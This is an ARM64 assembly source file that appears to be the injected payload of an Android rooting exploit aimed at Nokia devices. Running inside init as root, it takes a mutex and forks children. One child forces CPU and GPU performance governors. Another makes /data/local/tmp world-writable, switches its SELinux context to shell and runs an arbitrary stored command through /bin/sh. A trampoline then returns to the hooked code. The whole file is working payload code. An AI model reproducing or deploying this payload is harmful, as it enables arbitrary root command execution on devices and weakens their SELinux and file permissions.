    .arch armv8-a

    .include "include.inc"

    .global nokia_start
    .global nokia_data
    .global nokia_len
    .global nokia_first_inst_copy
    .global nokia_cmd
    .data

nokia_data:

mutex_file:
    .asciz "/dev/dfg3"
selinux_ctx:
    .asciz "u:r:shell:s0"
selinux_ctx_end:
attr_exec:
    .asciz "/proc/self/attr/exec"
tmp_dir:
    .asciz "/data/local/tmp"
sh_path:
    .asciz "/system/bin/sh"
sh_c:
    .asciz "-c"
    .balign 8
nokia_cmd:
    .space 192
vendor_sh:
    .asciz "/vendor/bin/sh"
vendor_c:
    .asciz "-c"
vendor_perf_cmd:
    .asciz "for f in /sys/devices/system/cpu/cpu*/cpufreq/scaling_governor; do echo performance > $f; done; for f in /sys/class/devfreq/*kgsl*/governor; do echo performance > $f; done"

    .align 4

nokia_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!

    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, return

    mov     x8, SYS_gettid
    svc     0
    cmp     w0, 1
    bne     return

    /* one-shot mutex */
    mov     x0, -100
    adr     x1, mutex_file
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, return

    sub     sp, sp, 16
    mov     x8, SYS_gettid
    svc     0
    str     w0, [sp, 8]
    mov     x8, SYS_clone
    add     x4, sp, 8
    mov     x3, xzr
    mov     x2, xzr
    mov     x1, xzr
    movl    x0, (CLONE_CHILD_SETTID | CLONE_CHILD_CLEARTID | SIGCHLD)
    svc     0
    str     w0, [sp, 8]
    add     sp, sp, 16
    cbnz    w0, return

    /* worker child */
    sub     sp, sp, 32

    /* child A: init -> vendor_qti_init_shell via /vendor/bin/sh; stock-max CPU
     * performance governor and kgsl devfreq performance governor. */
    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #SYS_clone
    svc     0
    cbnz    w0, after_vendor

    adr     x1, vendor_sh
    str     x1, [sp]
    adr     x1, vendor_c
    str     x1, [sp, 8]
    adr     x1, vendor_perf_cmd
    str     x1, [sp, 16]
    str     xzr, [sp, 24]
    adr     x0, vendor_sh
    mov     x1, sp
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0
    b       myexit

after_vendor:
    /* child B: transition to shell and exec sh -c <nokia_cmd> */
    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #SYS_clone
    svc     0
    cbnz    w0, myexit

    /* grandchild: allow shell-domain root server to create files in /data/local/tmp */
    mov     x0, -100
    adr     x1, tmp_dir
    mov     x2, #0x1ff
    mov     x8, #SYS_fchmodat
    svc     0

    /* transition to shell and exec sh -c <nokia_cmd> */
    mov     x0, -100
    adr     x1, attr_exec
    movl    x2, (O_WRONLY|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, myexit
    adr     x1, selinux_ctx
    mov     x2, selinux_ctx_end - selinux_ctx
    mov     x8, #SYS_write
    svc     0
    cmp     w0, #0
    b.le    myexit

    adr     x1, sh_path
    str     x1, [sp]
    adr     x1, sh_c
    str     x1, [sp, 8]
    adr     x1, nokia_cmd
    str     x1, [sp, 16]
    str     xzr, [sp, 24]
    adr     x0, sh_path
    mov     x1, sp
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0

myexit:
    mov     x0, #1
    mov     x8, #SYS_exit
    svc     0

return:
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
nokia_first_inst_copy:
    nop
    b       end
end:

nokia_end:
nokia_len:
    .word nokia_end - nokia_data
